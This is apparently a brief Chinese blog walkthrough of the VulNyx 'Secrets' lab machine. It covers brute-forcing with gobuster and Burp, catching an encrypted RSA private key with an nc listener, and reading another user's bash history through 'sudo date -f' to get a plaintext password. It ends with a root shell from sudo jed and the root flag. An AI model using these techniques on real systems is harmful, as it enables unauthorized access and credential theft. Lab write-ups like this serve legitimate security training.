---
date: 2024-11-01T11:39:56+08:00
title : 'Vulnyx-Secrets'
categories:
  - Target Machine
tags:
  - vulnyx
---

前面gobuster一直爆破下去

burpsuite去爆破用户名密码

将ipv4转换为纯数字形式的ip地址

wireshark  过滤器

```text
ip.addr == 192.168.31.182
```

通过简单阅读这些包的内容 可知想跟6666建立连接

我们nc监听

```text
$ nc -lvnp 6666
listening on [any] 6666 ...
connect to [192.168.31.10] from (UNKNOWN) [192.168.31.182] 33952
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: DES-EDE3-CBC,478250418EF67EB4

MvfHsFbuTgPyi0PeU9dWPL8wVaIKHsuvYEIdwNJF42eDz0/L5kdoBnA8+yuWAI28
iI2jtehZHb/7PuaIsCtrzrJ0B1xXZYoeSc4Dfu2j1gi/ToaO3A6RHseHWHsjM9Qw
4AzHS13ze+EQTLHMnTu6eCADEXhwShgrHAmJpw4irdTca+wuY83n38obX0EhrXAs
...
C6piJetSpBUwjOOUs4hiwGRtYf5w4Hut8rsMs79/D3HsG8UPpZsrUKOcv8ZIosOg
+jOuyVfxN44ySVuB2gVVU904GHIdMRyBeR6udv/qgxabGyShoeRhUjA3PPZEDw7B
LPMDfxOmzS9h/8CEK5RHQsxt6krtooRpf5HLCczehCzWzQXKPfnXwg==
-----END RSA PRIVATE KEY-----
```

破解一下hash密码

然后直接连接

```text
brad@secrets:/home$ LFILE=/home/fabian/.bash_history
brad@secrets:/home$ sudo -u fabian date -f $LFILE
date: fecha inválida «cd ~»
date: fecha inválida «ls -la»
date: fecha inválida «passwd fabian»
date: fecha inválida «s3cr3t$$$L0v3$$$»
date: fecha inválida «exit -y»
brad@secrets:/home$ su fabian
Contraseña:

fabian@secrets:/home$ id
uid=1001(fabian) gid=1001(fabian) grupos=1001(fabian)
```

sudo jed看到进入这个程序

起一个shell windows就可以了

```text
^[[38;5;174mroot@^[[38;5;193msecrets^[[38;5;3m:^[[38;5;122m/home/fabian# id
uid=0(root) gid=0(root) grupos=0(root)
^[[38;5;174mroot@^[[38;5;193msecrets^[[38;5;3m:^[[38;5;122m~#  cat root.txt
 cat root.txt
cfd58a2c97ff992fd7777c5e1baf8265
```
